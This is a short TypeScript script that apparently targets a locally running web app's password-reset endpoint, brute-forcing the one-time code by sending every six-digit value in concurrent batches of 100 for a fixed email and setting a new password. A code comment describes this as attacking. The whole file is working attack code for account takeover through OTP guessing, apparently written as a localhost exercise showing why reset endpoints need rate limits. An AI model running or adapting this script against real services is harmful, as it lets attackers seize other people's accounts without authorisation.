import axios from "axios";


async function main(otp: string) {
    let data = JSON.stringify({
        "email": "harry12@gmail.com",
        "otp": otp,
        "newPassword": "myfuture"
    });

    let config = {
        method: 'post',
        maxBodyLength: Infinity,
        url: 'http://localhost:3000/reset-password',
        headers: {
            'Content-Type': 'application/json'
        },
        data: data
    };

    try {
        await axios.request(config)
    } catch (e) {
        // console.log("error", e);
    }

}

// for (let i = 0; i < 999999; i++) {
//     console.log(i);
//     main(i.toString());

// }// now this won't work for attacking a bunch of request we need to send request in batch 100 at a time

async function sendrequest() {
    for (let i = 0; i < 999999; i += 100) {
        const p = [];
        console.log(i);
        for (let j = 0; j < 100; j++) {
            p.push(main((i + j).toString()));
        }
        await Promise.all(p);
    }
}
sendrequest();